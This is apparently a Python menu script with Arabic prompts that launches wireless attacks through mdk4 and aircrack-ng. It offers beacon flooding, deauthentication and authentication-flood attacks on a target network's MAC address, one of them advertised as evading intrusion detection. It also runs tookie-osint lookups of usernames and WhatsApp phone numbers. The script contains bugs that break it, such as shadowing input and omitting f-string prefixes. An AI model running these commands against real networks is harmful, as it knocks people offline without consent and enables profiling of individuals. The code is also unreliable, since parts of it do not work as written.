import os
import shutil
import sys
from subprocess import run

run("clear" , shell= True , check = False)

# شعار ارسلان
print("  __ _ _ __ ___  __ _| | __ _ _ __  ")
print(" / _` | '__/ __|/ _` | |/ _` | '_ \\ ")
print("| (_| | |  \\__ \\ (_| | | (_| | | | |")
print(" \\__,_|_|  |___/\\__,_|_|\\__,_|_| |_|")

# اعداد التحقق من الادوات
retry_count = 0
retry_limit = 3 

# التحقق من الادوات
def check_tools():
    global retry_count

    # التحقق من صلاحيات root
    if os.getuid() != 0:
        input("\n" + "يرجى اعادة تشغيل البرنامج بصلاحيات root")
        sys.exit(123)

    print("التحقق من الأدوات...")

    # التحقق من وجود الادوات
    aircrack = shutil.which('aircrack-ng')
    mdk4 = shutil.which('mdk4')
    tookie_osint = shutil.which('tookie-osint')

    aircrack_check = ""
    mdk4_check = ""
    tookie_check = ""

    # تثبيت aircrack-ng
    if aircrack == None:
        print("aircrack غير مثبت")
        print("سيتم تثبيته")
        run("bash ./Scripts/install_aircrack-ng.sh" , shell = True , check = False)
        aircrack_check = shutil.which('aircrack-ng') is not None
    else:
        aircrack_check = True

    # تثبيت mdk4
    if mdk4 == None:
        print("mdk4 غير مثبت")
        print("سيتم تثبيته")
        run("bash ./Scripts/install_mdk4.sh" , shell = True , check = False)
        mdk4_check = shutil.which('mdk4') is not None
    else:
        mdk4_check = True

    # تثبيت tookie-osint 
    if tookie_osint == None:
        print("tookie-osint غير مثبت")
        print("سيتم تثبيته")
        run("bash ./Scripts/install_tookie_osint.sh" , shell = True , check = False)
        tookie_check = shutil.which('tookie-osint') is not None
    else:
        tookie_check = True

    # التحقق النهائي
    if mdk4_check and aircrack_check and tookie_check:
        print("كل الأدوات مثبتة بنجاح")
    elif retry_count <= retry_limit:
        retry_count += 1
        check_tools()
    else :
        print("تم الوصول الى حد المحاولات الاقصى")
        print("فشل التحقق من الادوات :((((((((((( ")
        sys.exit()

def main(choice):
    input = str(choice)

    match inp:
        case "1":
            run("mdk4 wlp4s0mon b -h -c 1,6,11 -s 100", shell=True, check=False)
    
        case "2":
            print("جلب عنوان الـ MAC للشبكة باستخدام الخيار 2")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة: ")
            run(f"mdk4 wlp4s0mon d -B {adrs} -x -c 1,6,11:100", shell=True, check=False)
    
        case "3":
            print("جلب عنوان الـ MAC للشبكة باستخدام الخيار 3")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة: ")
            run(f"mdk4 wlp4s0mon d -B {adrs} -c 1,6,11:100", shell=True, check=False)
    
        case "4":
            print("جلب عنوان الـ MAC للشبكة باستخدام الخيار 4")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة: ")
            run(f"mdk4 wlp4s0mon a -a {adrs} -s 500", shell=True, check=False)
    
        case "5":
            run("airodump-ng wlp4s0mon", shell=True, check=False)
    
        case "6":
            osint()
    
        case "0":
            airmon()
    
        case "99":
            print("إلى اللقاء🫡👋")
            sys.exit(0)


def osint():
    #الخيارات
    run("clear" , shell=True , check=False)
    print("\n")
    print("1:البحث عن يوزر")
    print("2:البحث عن أسماء مستخدمين موجودين في ملف")
    print("3:البحث عن رقم هاتف في الواتساب")
    input_osint = input("إختر:")

    #الجمل الشرطية
    match input_osint:
        case "1":
            user = input("أدخل اليوزر الذي تريد البحث عنه:")  # noqa: F841
            run("tookie-osint -u {user}" , shell=True , check=False)
        case "2":
            print("يجب أن تكون أسماء المستخدمين في الملف كل واحد في سطر!")
            file = input("أدخل مسار الملف الذي يحتوي على أسماء المستخدمين:")  # noqa: F841
            run("tookie-osint -U {file}" , shell=True , check=False)    
        case "3":
            number = input("أدخل رقم الهاتف المراد البحث عنه:")  # noqa: F841
            run("tookie-osint -u {number} -W" , shell=True , check=False)

def airmon():
    global airmon_active

    if airmon_active == False:
        run("airmon-ng start wlp4s0" , shell=True , check=False)
        airmon_active = True
    else :
        run("airmon-ng stop wlp4s0mon" , shell=True , check=False)
        airmon_active = False


#التحقق من الأدوات
check_tools()

airmon_active = False

while True:
    #الخيارات
    print("\n")
    print("1:إنشاء شبكات وهمية")
    print("2:هجوم احترافي مع تجنب كشف أنظمة الحماية (IDS)")
    print("3:تنفيذ هجوم فصل مع التبديل بين القنوات 1 و 6 و 11")
    print("4:هجوم حجب المصادقة")
    print("5:عرض الشبكات ومعلومات مثل MAC address")
    print("6:البحث بأداة tookie-osint")
    print("==========================================================")
    print("0:تشغيل/إيقاف وضع المونيتر مود")
    print("99:sys.exit")
    print("==========================================================")

    #الإدخال  
    inp = input("إختر:")
    main(inp)
